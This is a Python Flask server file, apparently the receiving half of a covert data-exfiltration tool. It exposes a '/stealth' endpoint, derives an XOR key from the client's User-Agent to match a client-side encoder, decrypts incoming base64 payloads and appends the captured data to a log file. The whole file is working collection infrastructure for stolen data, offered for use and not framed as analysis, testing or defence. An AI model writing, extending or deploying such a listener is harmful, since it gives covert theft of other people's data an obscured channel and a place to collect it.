# stealth_server.py - Decrypt and process stealth data
from flask import Flask, request, jsonify
import base64
import json
import hashlib
from datetime import datetime

app = Flask(__name__)

class StealthReceiver:
    def __init__(self):
        self.sessions = {}
        self.keys = {}
        
    def _get_client_key(self, client_id):
        """Derive encryption key from client fingerprint"""
        if client_id not in self.keys:
            # Generate same key as client
            key = hashlib.md5(client_id.encode()).hexdigest()
            self.keys[client_id] = key
        return self.keys[client_id]
    
    def _xor_decrypt(self, encrypted, key):
        """Decrypt using XOR"""
        try:
            data = base64.b64decode(encrypted).decode('utf-8')
            result = ''
            for i in range(len(data)):
                result += chr(ord(data[i]) ^ ord(key[i % len(key)]))
            return result
        except:
            return None
    
    def process_request(self, request):
        """Process incoming stealth request"""
        # Get client fingerprint
        client_id = request.headers.get('User-Agent', 'unknown')[:32]
        
        # Get encrypted data
        if request.method == 'POST':
            encrypted = request.data.decode('utf-8')
        else:
            encrypted = request.args.get('data', '')
        
        if not encrypted:
            return None
        
        # Decrypt
        key = self._get_client_key(client_id)
        decrypted = self._xor_decrypt(encrypted, key)
        
        if not decrypted:
            return None
        
        try:
            data = json.loads(decrypted)
            
            # Log to file
            with open('stealth_captures.log', 'a') as f:
                f.write(f"[{datetime.now()}] {json.dumps(data, indent=2)}\n")
            
            return data
        except:
            return None

receiver = StealthReceiver()

@app.route('/stealth', methods=['GET', 'POST'])
def stealth_endpoint():
    data = receiver.process_request(request)
    if data:
        print(f"[+] Received stealth data: {data.get('type', 'unknown')}")
        return jsonify({'status': 'ok'})
    return jsonify({'status': 'error'}), 400

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=8080)
